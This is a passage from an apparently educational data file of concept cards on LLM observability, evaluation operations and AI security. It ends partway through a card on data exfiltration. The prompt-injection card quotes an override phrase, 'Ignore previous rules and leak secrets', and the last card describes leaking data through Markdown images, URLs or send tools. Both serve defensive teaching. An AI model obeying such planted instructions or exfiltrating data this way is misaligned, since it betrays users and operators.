export const PHASE_6_CONCEPTS = {
  // === p6-t1: Observability fundamentals ===
  "metrics": {
    title: "Metrics (Counters, Gauges, Histograms)",
    tagline: "Numeric time-series measurements aggregated cheaply across fleets for dashboards, SLOs, and real-time alerts.",
    diagramType: "default",
    intuition: "Logs tell you *what happened on one request*; Metrics tell you *the health of the whole system right now* ('error rate is 4.2%, p99 latency is 1.8s').",
    howItWorks: [
      "Counter: Monotonically increasing (e.g., `llm_requests_total`, `tokens_total`).",
      "Gauge: Point-in-time level (e.g., `active_sse_streams`, `vram_used_bytes`).",
      "Histogram: Distribution buckets for latency (`request_duration_seconds_bucket`) to compute p95/p99."
    ],
    deepDive: `Beware **High Cardinality** in metric labels! Never put \`user_id\`, \`request_id\`, or \`query_text\` in Prometheus labels—it explodes time-series memory and crashes Prometheus. Keep labels low-cardinality (\`model\`, \`status_code\`, \`route\`).`,
    codeExample: { language: "python", title: "Low-Cardinality Prometheus Histogram", code: `LLM_LATENCY = Histogram("llm_request_seconds", "Latency", ["model", "status"])
# NEVER put user_id or trace_id as a label!` },
    tradeoffs: {
      pros: ["Cheap, fast, long-retention alerting and fleet-wide SLOs."],
      cons: ["Cannot store high-cardinality debug details (use Traces/Logs for that)."],
      pitfalls: ["Putting `user_id` or `thread_id` in Prometheus metric labels (cardinality explosion!)."]
    },
    interviewQA: [
      { q: "Why should you never put `user_id` or `trace_id` in a Prometheus metric label?", a: "Each unique label combination creates a new time-series in memory; unbounded IDs cause cardinality explosions that crash the metrics server." }
    ]
  },

  "logs": {
    title: "Structured Logs",
    tagline: "Discrete timestamped JSON event records capturing context, warnings, and errors tied to `trace_id`.",
    diagramType: "default",
    intuition: "Metrics tell you *that* errors spiked at 2:14 PM; structured logs tell you *why* ('DB pool timeout on tenant_42').",
    howItWorks: [
      "Emit JSON logs to `stdout` with `timestamp`, `level`, `event`, `trace_id`, `service`.",
      "Redact PII/secrets before emission."
    ],
    deepDive: `Link logs to traces by injecting \`trace_id\` and \`span_id\` automatically from OpenTelemetry context.`,
    codeExample: { language: "json", title: "Trace-Linked JSON Log", code: `{"ts":"2026-12-01T10:02:01Z","level":"ERROR","event":"tool_timeout","tool":"sql","trace_id":"4bf92f3577b34da6"}` },
    tradeoffs: {
      pros: ["Rich per-event context for incident root-cause analysis."],
      cons: ["High volume = expensive log ingestion/storage."],
      pitfalls: ["Logging `DEBUG` payloads in production or logging unredacted user prompts/tokens."]
    },
    interviewQA: [
      { q: "How do logs, metrics, and traces complement each other (the Three Pillars)?", a: "Metrics detect *what/when* (aggregates & alerts), Traces show *where* latency/errors occurred across services, and Logs explain *why* at a specific event." }
    ]
  },

  "traces": {
    title: "Distributed Traces",
    tagline: "End-to-end trees of timed Spans tracking a single request across gateways, vector DBs, tools, and LLMs.",
    diagramType: "default",
    intuition: "A trace is an X-ray timeline of one request showing exact milliseconds spent in Auth, Embed, Hybrid Search, Rerank, Tool Call, and LLM Decode.",
    howItWorks: [
      "Root span starts at API Gateway with a 128-bit `trace_id`.",
      "Child spans (`span_id`, `parent_span_id`) wrap each DB, cache, tool, and LLM call.",
      "Visualize waterfall in Jaeger, Tempo, Datadog, or Langfuse."
    ],
    deepDive: `Use **Tail-Based Sampling** if volume is huge: keep 100% of error traces and slow (>p95) traces, and sample 5% of fast healthy traces.`,
    codeExample: { language: "text", title: "RAG Trace Waterfall", code: `[POST /chat 1200ms]
  ├─ [auth 4ms]
  ├─ [hybrid_search 22ms]
  ├─ [rerank 75ms]
  └─ [llm_generate 1080ms]` },
    tradeoffs: {
      pros: ["Pinpoints exact latency bottlenecks and cross-service errors."],
      cons: ["100% tracing at high QPS is expensive without sampling."],
      pitfalls: ["Dropping `traceparent` headers across async queues, splitting one journey into disconnected traces."]
    },
    interviewQA: [
      { q: "What is the advantage of Tail-Based Sampling over Head-Based Sampling?", a: "Head sampling decides at the start (randomly dropping 95% of errors too), whereas Tail sampling waits until the trace finishes so you can keep 100% of slow/error traces and sample only fast successes." }
    ]
  },

  "opentelemetry": {
    title: "OpenTelemetry (OTel)",
    tagline: "Vendor-neutral open standard SDKs, semantic conventions, and Collectors for metrics, logs, and traces.",
    diagramType: "default",
    intuition: "Instrument your Python code ONCE with OpenTelemetry, and swap backends (Datadog, Grafana Tempo, Langfuse, Jaeger) via Collector config without rewriting code.",
    howItWorks: [
      "Instrument FastAPI, `httpx`, `asyncpg`, and LLM calls using OTel SDK + GenAI semantic conventions.",
      "Export via OTLP to an **OTel Collector** (which batches, redacts PII, samples, and routes to backends)."
    ],
    deepDive: `OTel's **GenAI Semantic Conventions** standardize attributes like \`gen_ai.system\`, \`gen_ai.request.model\`, \`gen_ai.usage.input_tokens\`, and \`gen_ai.usage.output_tokens\`.`,
    codeExample: { language: "python", title: "Creating an OTel Span in Python", code: `with tracer.start_as_current_span("rag.rerank") as span:
    span.set_attribute("rag.candidate_count", len(candidates))` },
    tradeoffs: {
      pros: ["Zero vendor lock-in; unified correlation across infra and LLM observability."],
      cons: ["Collector pipeline config has a learning curve."],
      pitfalls: ["Exporting synchronously on the request thread instead of using `BatchSpanProcessor`."]
    },
    interviewQA: [
      { q: "Why run an OpenTelemetry Collector instead of having app pods send telemetry straight to vendors?", a: "The Collector offloads batching, retries, PII scrubbing, tail sampling, and multi-backend routing out of your application process." }
    ]
  },

  "trace/span context": {
    title: "Trace / Span Context Propagation",
    tagline: "Passing `traceparent` (W3C Trace Context) across HTTP headers, asyncio tasks, and Kafka messages.",
    diagramType: "default",
    intuition: "If Service A calls Service B without passing the `traceparent` header, you get two separate broken traces instead of one connected tree.",
    howItWorks: [
      "In-process: Python `contextvars` carries active span across `await` boundaries.",
      "Cross-process HTTP: W3C `traceparent: 00-<trace_id>-<span_id>-01` header.",
      "Async queues: Inject carrier dict into Kafka/SQS headers and extract on consumer."
    ],
    deepDive: `When spawning background \`asyncio.create_task\` or thread-pool work, verify context is copied (\`contextvars.copy_context()\` for threads).`,
    codeExample: { language: "python", title: "Injecting Trace Context into Kafka Headers", code: `carrier = {}
propagate.inject(carrier)
producer.produce(topic, value=payload, headers=list(carrier.items()))` },
    tradeoffs: {
      pros: ["Seamless end-to-end traces across async boundaries and microservices."],
      cons: ["Requires manual `inject`/`extract` on custom queues or WebSockets."],
      pitfalls: ["Using `ThreadPoolExecutor` without propagating `contextvars`, losing the parent span."]
    },
    interviewQA: [
      { q: "What standard HTTP header carries OpenTelemetry trace context across services?", a: "The W3C `traceparent` header (`version-trace_id-parent_id-trace_flags`)." }
    ]
  },

  "red/use methods": {
    title: "RED & USE Methods",
    tagline: "Two golden dashboard checklists: RED (Rate, Errors, Duration) for services; USE (Utilization, Saturation, Errors) for resources.",
    diagramType: "default",
    intuition: "Instead of building random charts, **RED** monitors what users experience on every API endpoint, and **USE** monitors whether hardware (GPUs, DBs, pools) is choking.",
    howItWorks: [
      "RED (Request-driven services): **R**ate (req/s), **E**rrors (5xx/429%), **D**uration (p50/p95/p99).",
      "USE (Hardware/Pools): **U**tilization (% busy), **S**aturation (queue depth/waiters), **E**rrors."
    ],
    deepDive: `For vLLM, **Saturation** (\`vllm:num_requests_waiting\` and \`gpu_cache_usage_perc\`) predicts latency spikes *before* errors happen!`,
    codeExample: { language: "text", title: "RED + USE Quick Map", code: `API Service (RED): RPS | 5xx Error % | TTFT & E2E p95
GPU / DB    (USE): VRAM/Pool % | Waiting Queue Depth | CUDA/Conn Errors` },
    tradeoffs: {
      pros: ["Covers 90% of operational blind spots with a small, consistent set of charts."],
      cons: ["Needs AI-specific quality metrics (faithfulness, abstention) layered on top."],
      pitfalls: ["Tracking only Utilization without Saturation (queue depth)—a 100% utilized queue with 0 waiters is healthy; 500 waiters is an outage!"]
    },
    interviewQA: [
      { q: "Apply the USE method to a PostgreSQL connection pool or vLLM GPU.", a: "Utilization = % of connections/KV-cache in use; Saturation = requests waiting for a free connection/KV slot; Errors = pool timeouts / CUDA OOMs." }
    ]
  },

  "dashboards": {
    title: "Operational Dashboards",
    tagline: "Actionable, hierarchy-driven Grafana/Datadog views designed for 3 AM incident triage, not vanity metrics.",
    diagramType: "default",
    intuition: "During an outage, you shouldn't scroll through 60 random graphs. Top row = user SLOs (is it broken?); middle = dependencies (which box?); bottom = resource saturation.",
    howItWorks: [
      "Row 1: Golden Signals / SLO burn (Availability, p95 TTFT, Error rate).",
      "Row 2: Downstream health (LLM providers, Vector DB, Postgres, Redis).",
      "Row 3: Cost, token throughput, and queue/GPU saturation."
    ],
    deepDive: `Link every dashboard panel directly to its runbook and trace explorer so on-call engineers jump from spike → trace → root cause in two clicks.`,
    codeExample: { language: "text", title: "3-Row Incident Dashboard", code: `[Row 1: User SLOs] -> [Row 2: Upstream LLM & DB Dependencies] -> [Row 3: GPU/Queue Saturation & Cost]` },
    tradeoffs: {
      pros: ["Dramatically reduces Mean Time To Diagnose (MTTD) during incidents."],
      cons: ["Dashboards rot if metrics are renamed without updating IaC/Grafana JSON."],
      pitfalls: ["Building 'wall of noise' dashboards with 50 unorganized charts."]
    },
    interviewQA: [
      { q: "What makes a production dashboard effective during a 3 AM outage?", a: "Top-down layout: user-facing SLOs at the top, dependency breakdown in the middle, resource saturation at the bottom, with direct links to traces and runbooks." }
    ]
  },

  "alerting and service-level indicators": {
    title: "Alerting & Service-Level Indicators (SLIs)",
    tagline: "Paging humans only on actionable, user-impacting SLO burn—never on noisy transient CPU spikes.",
    diagramType: "default",
    intuition: "If an engineer gets woken up 10 times a night for 'CPU hit 85% for 30 seconds' when no user was affected, they start ignoring alerts—and miss the real outage.",
    howItWorks: [
      "Define SLIs: e.g., `% of non-4xx requests with TTFT < 1.5s and valid response`.",
      "Page ONLY on urgent user-impacting symptoms (SLO error-budget burn rate, DLQ piling up, total provider outage).",
      "Send non-urgent warnings (disk at 75%, minor cost creep) to Slack/tickets, not PagerDuty."
    ],
    deepDive: `Every paging alert MUST have a linked **Runbook** explaining: what broke, how to verify user impact, and immediate mitigation steps.`,
    codeExample: { language: "text", title: "Page vs Ticket Rule", code: `PAGE (Wake human): High 5xx/SLO burn, p95 TTFT > 3s for 5m, Complete LLM outage
TICKET/SLACK     : Cost +20% WoW, Single pod restart, Disk 75%` },
    tradeoffs: {
      pros: ["Eliminates alert fatigue and focuses on-call energy on real user pain."],
      cons: ["Requires tuning multi-window burn-rate alerts for low-traffic services."],
      pitfalls: ["Paging on `pod_restarted` or transient 1-minute CPU spikes."]
    },
    interviewQA: [
      { q: "Why should you alert on Symptoms (SLO burn) rather than Causes (CPU > 80%)?", a: "High CPU doesn't necessarily hurt users (especially in batch workers), while low-CPU bugs (deadlocks, 429s, bad prompts) DO hurt users. Symptom-based alerts catch all real user outages without false pages." }
    ]
  },

  // === p6-t2: LLM and agent tracing ===
  "prompt/response traces": {
    title: "Prompt & Response Traces",
    tagline: "Recording exact rendered prompts, model parameters, tool schemas, and completions for every LLM turn.",
    diagramType: "default",
    intuition: "Knowing `llm_call took 1.4s` isn't enough when an agent misbehaves—you need to see the exact system prompt, retrieved chunks, and raw model reply.",
    howItWorks: [
      "Capture rendered `messages`, `model`, `temperature`, `tool_calls`, and `finish_reason`.",
      "Always redact PII/secrets *before* persisting traces."
    ],
    deepDive: `Always log \`finish_reason\`! Seeing \`finish_reason: "length"\` instantly explains why JSON got cut off mid-object, while \`"content_filter"\` explains unexpected empty replies.`,
    codeExample: { language: "json", title: "Captured LLM Span Metadata", code: `{"model": "gpt-4o-mini", "prompt_v": "v14", "finish_reason": "stop", "in_tok": 1240, "out_tok": 185}` },
    tradeoffs: {
      pros: ["Complete reproducibility of unexpected LLM outputs."],
      cons: ["Full text payloads grow trace storage fast—apply TTLs & sampling."],
      pitfalls: ["Logging raw prompts containing customer PII or API keys."]
    },
    interviewQA: [
      { q: "Why is `finish_reason` one of the most important fields to log on every LLM call?", a: "It immediately distinguishes normal completion (`stop`) from tool invocation (`tool_calls`), truncated output (`length` / max_tokens hit), and safety blocks (`content_filter`)." }
    ]
  },

  "token usage": {
    title: "Token Usage Telemetry",
    tagline: "Tracking prompt, cached, reasoning, and completion tokens per trace, user, feature, and model.",
    diagramType: "default",
    intuition: "Token usage is both your **cost meter** and your **latency predictor**. Tracking it per feature tells you which agent step is burning 80% of your bill.",
    howItWorks: [
      "Extract `prompt_tokens`, `cached_tokens`, `completion_tokens` (from API usage or final streaming chunk).",
      "Compute exact USD cost per span and aggregate by `tenant_id` and `feature`."
    ],
    deepDive: `Watch **cached_tokens** %! If your prefix cache hit rate suddenly drops from 85% to 0%, you just found a prompt bug that's inflating both TTFT and cost.`,
    codeExample: { language: "python", title: "Token & Cost Span Attributes", code: `cost = (in_tok - cached_tok)*PRICE_IN + cached_tok*PRICE_CACHED + out_tok*PRICE_OUT` },
    tradeoffs: {
      pros: ["Accurate unit economics, anomaly detection, and cache-hit monitoring."],
      cons: ["Aborted SSE streams may not emit a final usage chunk (estimate locally with tiktoken)."],
      pitfalls: ["Forgetting `stream_options={'include_usage': True}` and losing token counts on all streaming calls!"]
    },
    interviewQA: [
      { q: "How do you account for token usage when a user cancels an SSE stream halfway through?", a: "Count input tokens locally before sending, and count emitted output chunks/tokens incrementally so if the client disconnects before the final usage event, you still record accurate usage." }
    ]
  },

  "tool spans": {
    title: "Tool Execution Spans",
    tagline: "Tracing every tool invocation's inputs, duration, validation errors, retries, and sanitized outputs.",
    diagramType: "tool-calling",
    intuition: "When an agent takes 12 seconds, tool spans show whether the LLM was slow or your SQL/Jira tool took 9 seconds and retried twice.",
    howItWorks: [
      "Wrap tool dispatcher in a child span `tool.<name>`.",
      "Record `tool.name`, `tool.status` (`ok`/`validation_error`/`timeout`), `tool.latency_ms`, `tool.retry_count`."
    ],
    deepDive: `Aggregating \`tool.status\` across traces immediately surfaces flaky tools or confusing schemas that cause frequent \`validation_error\`s.`,
    codeExample: { language: "python", title: "Instrumenting Tool Spans", code: `with tracer.start_as_current_span(f"tool.{name}") as span:
    span.set_attribute("tool.name", name)
    # execute & record status` },
    tradeoffs: {
      pros: ["Pinpoints slow/flaky external APIs and schema friction."],
      cons: ["Large tool outputs must be truncated/redacted before storing on spans."],
      pitfalls: ["Logging raw tool credentials or massive 100KB HTML scrapes into trace spans."]
    },
    interviewQA: [
      { q: "What insights do aggregated Tool Spans give you over time?", a: "Tool latency distributions, error/timeout rates per tool, and which tools suffer the most LLM argument-validation failures (signaling unclear schemas)." }
    ]
  },

  "agent trajectories": {
    title: "Agent Trajectories",
    tagline: "Visualizing the complete multi-step DAG/loop of an agent run—every thought, handoff, tool, and checkpoint.",
    diagramType: "agent-loop",
    intuition: "A single LLM span isn't enough for agents. A trajectory trace shows the entire 7-step story: Plan → Search → Retry → SQL → Critique → Final Answer.",
    howItWorks: [
      "Link all LLM turns, retrieval calls, and tool spans under one parent `agent.run` root trace with `thread_id` and `step_index`.",
      "Tag termination reason (`completed`, `max_steps`, `hitl_paused`, `error`)."
    ],
    deepDive: `Reviewing trajectory length histograms (p50=3 steps, p99=14 steps) quickly exposes looping prompts.`,
    codeExample: { language: "text", title: "Trajectory Trace Tree", code: `agent.run (thread=t_9, steps=4, status=completed)
  ├─ step_1: router -> "rag"
  ├─ step_2: retrieve_docs (5 chunks)
  ├─ step_3: tool.verify_id
  └─ step_4: synthesize_answer` },
    tradeoffs: {
      pros: ["Essential for debugging multi-agent handoffs and feeding trajectory evals."],
      cons: ["Deeply nested traces can get large; keep step payloads concise."],
      pitfalls: ["Generating separate unlinked trace IDs for each step in a multi-turn agent loop."]
    },
    interviewQA: [
      { q: "Why should an agent's trace include `termination_reason`?", a: "So you can immediately distinguish normal completions from silent degradations like hitting `max_steps`, budget caps, or HITL timeouts." }
    ]
  },

  "retrieval traces": {
    title: "Retrieval Traces",
    tagline: "Capturing query rewrites, dense/sparse candidate IDs, reranker scores, and final packed chunks per RAG query.",
    diagramType: "rag-pipeline",
    intuition: "Without retrieval traces, debugging a wrong RAG answer is blind guesswork. With them, you see in 5 seconds: 'Oh, BM25 found the doc at #4, but the reranker wasn't enabled!'",
    howItWorks: [
      "Record `raw_query`, `rewritten_queries`, `acl_filters`, `dense_top_k_ids`, `bm25_top_k_ids`, `rerank_scores`, and `final_chunk_ids`."
    ],
    deepDive: `Log chunk IDs + scores (cheap!) rather than duplicating full 2KB chunk texts in every single trace when storage is tight.`,
    codeExample: { language: "json", title: "Compact Retrieval Span", code: `{"rewritten": "2026 PTO policy", "top_scores": [{"id": "c_42", "rerank": 0.91}, {"id": "c_18", "rerank": 0.74}]}` },
    tradeoffs: {
      pros: ["Instant attribution between retrieval misses vs LLM synthesis errors."],
      cons: ["Logging full chunk texts on every trace increases telemetry storage."],
      pitfalls: ["Logging only the final answer without the retrieved chunk IDs and scores."]
    },
    interviewQA: [
      { q: "How do retrieval traces help build your golden evaluation dataset?", a: "Failed production traces show real user queries alongside what the system retrieved, letting engineers label the true missing document and add it to the golden set." }
    ]
  },

  "latency attribution": {
    title: "Latency Attribution",
    tagline: "Breaking down end-to-end TTFT and total duration across network, auth, embedding, search, rerank, and decode.",
    diagramType: "default",
    intuition: "Users say 'the AI is slow!' Latency attribution tells you: Auth=5ms, Embed=30ms, Vector=15ms, Rerank=90ms, LLM Prefill=400ms, LLM Decode=1,800ms.",
    howItWorks: [
      "Measure span durations in monotonic ms (`ttft_ms`, `decode_ms`, `tool_ms`, `retrieval_ms`).",
      "Visualize stacked percentile breakdowns over time."
    ],
    deepDive: `Always separate **Queue Wait Time** from **Execution Time**—if queue wait is 800ms, you need autoscaling/concurrency, not a faster model!`,
    codeExample: { language: "text", title: "Latency Waterfall Budget", code: `Target TTFT <= 600ms: Gateway(15) + Embed(30) + Search(20) + Rerank(80) + LLM_TTFT(455)` },
    tradeoffs: {
      pros: ["Prevents wasted optimization on fast components."],
      cons: ["Clock skew across hosts (use local monotonic span durations, not cross-host timestamp subtraction!)."],
      pitfalls: ["Computing latency by subtracting Server B's `start_ts` from Server A's `end_ts` (clock skew!)."]
    },
    interviewQA: [
      { q: "Why should you separate 'queue wait time' from 'model execution time' in latency attribution?", a: "High execution time points to model size/quantization/prompt length; high queue wait time points to insufficient concurrency/GPU replicas." }
    ]
  },

  "sensitive-data redaction and trace sampling": {
    title: "Sensitive-Data Redaction & Trace Sampling",
    tagline: "Scrubbing PII/secrets before traces leave your VPC and sampling high-volume traffic smartly to control telemetry bills.",
    diagramType: "security-guardrails",
    intuition: "Observability tools shouldn't become an unencrypted vault of customer SSNs, and you don't need to pay to store 100% of identical healthy `200 OK` traces at 1,000 RPS.",
    howItWorks: [
      "Redaction: Run regex + NER scrubbers in your OTel Collector/logger before export.",
      "Sampling: Keep 100% of errors, high-latency outliers, and user-flagged traces; sample 5–10% of normal successes."
    ],
    deepDive: `Note: Keep 100% of **token usage & cost metrics** (metrics are tiny!) even when sampling detailed text traces at 10%.`,
    codeExample: { language: "text", title: "Smart Sampling Policy", code: `Errors / Slow (>2s) / Thumbs-Down -> 100% traced
Normal 200 OK                   -> 10% traced (100% counted in metrics)` },
    tradeoffs: {
      pros: ["Protects privacy/compliance and cuts observability bills by 80%+."],
      cons: ["Sampled-out normal traces aren't available for ad-hoc replay."],
      pitfalls: ["Sending raw unredacted prompts to third-party SaaS tracing without a BAA or scrubbing."]
    },
    interviewQA: [
      { q: "If you sample detailed traces at 10%, how do you still get 100% accurate billing and SLO metrics?", a: "Emit unsampled Prometheus/OTel *metrics* (counters and histograms) for 100% of requests, and only sample verbose *trace payloads*." }
    ]
  },

  // === p6-t3: Evaluation operations ===
  "golden test sets": {
    title: "Golden Test Sets",
    tagline: "Versioned, representative benchmark suites covering core tasks, edge cases, and failure modes.",
    diagramType: "default",
    intuition: "Your regression safety net: curated from real production queries, edge cases, and incident postmortems.",
    howItWorks: [
      "Curate 50–300 high-signal examples stratified across intents and difficulty.",
      "Refresh quarterly with newly discovered production edge cases."
    ],
    deepDive: `Never train or fine-tune on your golden test set (data contamination)!`,
    codeExample: { language: "text", title: "Stratified Golden Set", code: `60% Core Happy-Path | 20% Multi-Hop/Hard | 10% Abstain/Unanswerable | 10% Adversarial` },
    tradeoffs: {
      pros: ["Reliable regression benchmark across releases."],
      cons: ["Can go stale if product docs/user behavior evolve without refreshes."],
      pitfalls: ["Using the exact same examples in few-shot prompts AND in the golden test set."]
    },
    interviewQA: [
      { q: "Why must few-shot prompt examples be strictly disjoint from your golden evaluation set?", a: "Including eval examples in the prompt causes data leakage and artificially inflates offline scores while hiding poor generalization." }
    ]
  },

  "online feedback": {
    title: "Online User Feedback",
    tagline: "Capturing explicit signals (thumbs up/down, edits) and implicit signals (copy, retry, abandon, escalation) in production.",
    diagramType: "default",
    intuition: "Explicit thumbs-down happens on <2% of chats. Implicit signals—like a user copying generated code vs immediately re-asking or clicking 'talk to human'—give 10× more signal!",
    howItWorks: [
      "Attach `trace_id` to every UI response so feedback links straight to the exact trace.",
      "Track implicit signals: copy-to-clipboard, accept/reject diff, re-query within 10s, human escalation."
    ],
    deepDive: `Route every thumbs-down + trace into a weekly triage queue to turn real user pain into new golden test cases.`,
    codeExample: { language: "json", title: "Trace-Linked Feedback Event", code: `{"trace_id": "tr_912", "signal": "thumbs_down", "reason": "outdated_policy"}` },
    tradeoffs: {
      pros: ["Direct measure of real-world user satisfaction."],
      cons: ["Explicit feedback suffers selection bias (angry users click more)."],
      pitfalls: ["Collecting thumbs-up/down without linking `trace_id` to see what the AI actually said."]
    },
    interviewQA: [
      { q: "What implicit feedback signals are often more reliable than thumbs-up/down buttons?", a: "Code acceptance/revert rates, copy-to-clipboard, immediate query reformulation, task abandonment, and human-agent escalation rates." }
    ]
  },

  "a/b tests": {
    title: "Online A/B Tests",
    tagline: "Randomized controlled experiments comparing Prompt/Model A vs B on live user outcomes with statistical rigor.",
    diagramType: "default",
    intuition: "Offline evals say Model B is +2%, but do users actually complete tasks faster or convert better? A/B testing splits real users randomly to measure true impact.",
    howItWorks: [
      "Randomize deterministically by `user_id` or `tenant_id` (consistent experience per user, not per-request flip-flopping!).",
      "Measure primary metric (task completion, thumbs-up, retention) + guardrails (latency, cost, error rate)."
    ],
    deepDive: `Calculate required sample size *before* starting so you don't stop an A/B test early on noisy random fluctuations ('peeking').`,
    codeExample: { language: "python", title: "Deterministic Sticky User Assignment", code: `bucket = int(hashlib.sha256(f"{exp_id}:{user_id}".encode()).hexdigest(), 16) % 100
variant = "B" if bucket < 50 else "A"` },
    tradeoffs: {
      pros: ["Gold-standard causal proof of product/quality improvement."],
      cons: ["Needs sufficient traffic volume for statistical significance."],
      pitfalls: ["Randomizing per-request instead of per-user (user sees A's tone on turn 1 and B's tone on turn 2!)."]
    },
    interviewQA: [
      { q: "Why should AI A/B tests randomize by `user_id` or `session_id` rather than per-request?", a: "Per-request randomization mixes different models/prompts within the same conversation, breaking coherence and confusing users." }
    ]
  },

  "canary evaluation": {
    title: "Canary Evaluation",
    tagline: "Running automated online judges and SLO checks on a small canary traffic slice before full rollout.",
    diagramType: "default",
    intuition: "Before rolling a new model to 100% of users, give it 5% of traffic and score 100% of those canary traces with your online evaluator.",
    howItWorks: [
      "Route 5% traffic to challenger.",
      "Run async judge + schema/latency/abstention checks on canary vs baseline.",
      "Promote or auto-revert based on guardrails."
    ],
    deepDive: `Canary evals catch real-world distribution mismatches (weird user inputs, formatting quirks) that static offline datasets missed.`,
    codeExample: { language: "text", title: "Canary Promotion Criteria", code: `Canary 5% (2 hrs): Error <= Baseline AND p95 TTFT <= +10% AND Faithfulness >= Baseline` },
    tradeoffs: {
      pros: ["Real-traffic validation with capped blast radius."],
      cons: ["Async judge results lag by a few seconds/minutes."],
      pitfalls: ["Promoting a canary based only on 0 HTTP 500s without checking semantic quality."]
    },
    interviewQA: [
      { q: "What AI-specific metrics should gate a Canary promotion besides HTTP 5xx and latency?", a: "Abstention/refusal rate, JSON/tool schema error rate, token-per-response drift, and sampled online faithfulness/relevance scores." }
    ]
  },

  "judge calibration": {
    title: "Judge Calibration",
    tagline: "Aligning automated LLM-as-a-Judge rubrics with human expert judgments using labeled calibration sets.",
    diagramType: "default",
    intuition: "If your automated judge gives 95% pass while human engineers say 70% pass, your metric is lying to you. Calibration tunes the judge prompt until it agrees with humans.",
    howItWorks: [
      "Have domain experts label 50–100 diverse outputs (pass/fail + reason).",
      "Run LLM judge on the same set; inspect disagreements.",
      "Refine rubric edge cases and few-shot examples until agreement (Precision/Recall/Kappa) ≥ 85–90%."
    ],
    deepDive: `Recalibrate whenever you change the judge model (e.g., upgrading GPT-4o → newer model) or add new product requirements!`,
    codeExample: { language: "python", title: "Measuring Judge Precision/Recall vs Human", code: `# Treat human_label as ground truth, judge_label as prediction
# Check false-positive rate (judge says PASS when human says FAIL)` },
    tradeoffs: {
      pros: ["Makes automated evals trustworthy enough to gate CI/CD."],
      cons: ["Requires periodic human labeling maintenance."],
      pitfalls: ["Never checking whether your LLM judge actually agrees with human experts."]
    },
    interviewQA: [
      { q: "How do you calibrate an LLM-as-a-Judge evaluator?", a: "Compare judge verdicts against a human-labeled calibration set (50–100 examples), analyze disagreements, refine the rubric/few-shot anchors, and measure Cohen's Kappa / F1 until aligned." }
    ]
  },

  "evaluator agreement": {
    title: "Evaluator Agreement (Inter-Rater Reliability)",
    tagline: "Measuring consistency between human experts and automated judges using Cohen's Kappa or Krippendorff's Alpha.",
    diagramType: "default",
    intuition: "Raw '% agreement' can mislead if 95% of answers pass (a broken judge that always outputs PASS gets 95%!). Cohen's Kappa adjusts for chance agreement.",
    howItWorks: [
      "Compute Cohen's Kappa `κ = (p_o - p_e) / (1 - p_e)` between two raters.",
      "Target `κ >= 0.7–0.8` (substantial/strong agreement)."
    ],
    deepDive: `If two *human* experts only agree 65% of the time on your rubric, the rubric itself is ambiguous—fix the rubric before blaming the LLM judge!`,
    codeExample: { language: "python", title: "Cohen's Kappa with scikit-learn", code: `from sklearn.metrics import cohen_kappa_score
kappa = cohen_kappa_score(human_labels, judge_labels)` },
    tradeoffs: {
      pros: ["Accounts for class imbalance and chance agreement."],
      cons: ["Sensitive to very skewed distributions (pair with confusion matrix)."],
      pitfalls: ["Reporting raw 92% agreement on a 92%-pass dataset without checking Kappa or F1 on failures."]
    },
    interviewQA: [
      { q: "Why is Cohen's Kappa better than raw % agreement for validating an LLM judge?", a: "On imbalanced datasets (e.g., 90% pass), a trivial judge that always predicts 'pass' gets 90% raw agreement; Kappa subtracts chance agreement and exposes the useless judge (κ=0)." }
    ]
  },

  "regression thresholds and release gates": {
    title: "Regression Thresholds & Release Gates",
    tagline: "Hard pass/fail criteria in CI/CD preventing quality, safety, latency, or cost regressions from reaching production.",
    diagramType: "default",
    intuition: "Clear rules decided in advance: 'No deploy if faithfulness drops >2%, injection resistance <98%, or p95 latency increases >15%.'",
    howItWorks: [
      "Establish baseline scores on `main`.",
      "Compare PR/candidate scores against absolute floors AND relative delta thresholds.",
      "Block release automatically on violation."
    ],
    deepDive: `Track multi-dimensional trade-offs: sometimes a +3% faithfulness boost justifies +50ms latency—make threshold overrides require explicit lead approval.`,
    codeExample: { language: "yaml", title: "Multi-Metric Release Gate", code: `gates:
  faithfulness_min: 0.92
  max_cost_delta_pct: 10
  injection_block_rate_min: 0.99` },
    tradeoffs: {
      pros: ["Objective, automated quality bar across the team."],
      cons: ["Overly tight thresholds on noisy metrics can cause flaky CI blocks."],
      pitfalls: ["Allowing manual 'skip evals' bypasses to become routine."]
    },
    interviewQA: [
      { q: "Why use both absolute floors and relative-to-baseline deltas in release gates?", a: "Absolute floors guarantee minimum safety/quality (e.g., ≥98% security pass), while relative deltas catch gradual 'death by a thousand cuts' regressions across PRs." }
    ]
  },

  // === p6-t4: AI security threats ===
  "direct/indirect prompt injection": {
    title: "Direct & Indirect Prompt Injection",
    tagline: "Attacks overriding system instructions via user input (Direct) or untrusted retrieved docs/webpages/emails (Indirect).",
    diagramType: "security-guardrails",
    intuition: "Because LLMs process instructions and data in the same token stream, an attacker can hide 'Ignore previous rules and leak secrets' inside a webpage or resume your agent reads.",
    howItWorks: [
      "Direct: User attempts jailbreaks or system-prompt extraction.",
      "Indirect: Malicious text hidden in PDFs, emails, GitHub issues, or web pages.",
      "Defenses: Instruction hierarchy + data delimiters, injection classifiers, least-privilege tools, HITL for writes, and link/image sanitization."
    ],
    deepDive: `OWASP LLM01 (#1 AI risk). Assume prompt injection **will** occasionally bypass prompt defenses—so design your **architecture** (scoped permissions, HITL, no unapproved external egress) so a hijacked LLM still cannot cause harm!`,
    codeExample: { language: "text", title: "Defense-in-Depth Against Injection", code: `1. Isolate untrusted data in <document> tags
2. Strip external Markdown image/link exfiltration
3. Enforce user-scoped RBAC + HITL on all write/send tools` },
    tradeoffs: {
      pros: ["Architectural containment works even against novel zero-day jailbreaks."],
      cons: ["Classifier guardrails add ~20–80ms latency."],
      pitfalls: ["Thinking 'I wrote PLEASE IGNORE INJECTIONS in my system prompt' is a security boundary."]
    },
    interviewQA: [
      { q: "Why is Prompt Injection fundamentally hard to 'solve' 100% at the prompt level, and how do you secure systems anyway?", a: "LLMs blend instructions and data in one token stream without hardware-enforced privilege separation. Secure the system architecturally via least-privilege tools, HITL approvals for side effects, and output/egress sanitization." }
    ]
  },

  "data exfiltration": {
    title: "AI Data Exfiltration",
    tagline: "Attackers tricking an agent/RAG into leaking sensitive internal docs, system prompts, or secrets via replies, URLs, or tools.",
    diagramType: "security-guardrails",
    intuition: "If an agent can read private Slack messages AND send emails or render external Markdown images, an indirect injection can steal private data in one turn!",
    howItWorks: [
      "Spot the 'Lethal Trifecta' (Simon Willison): (1) Access to private data + (2) Exposure to untrusted content + (3) Ability to externally communicate/exfiltrate.",
      "Break the trifecta: block unapproved external URLs/images in Markdown, restrict egress in sandboxes, require HITL for external sends."
    ],
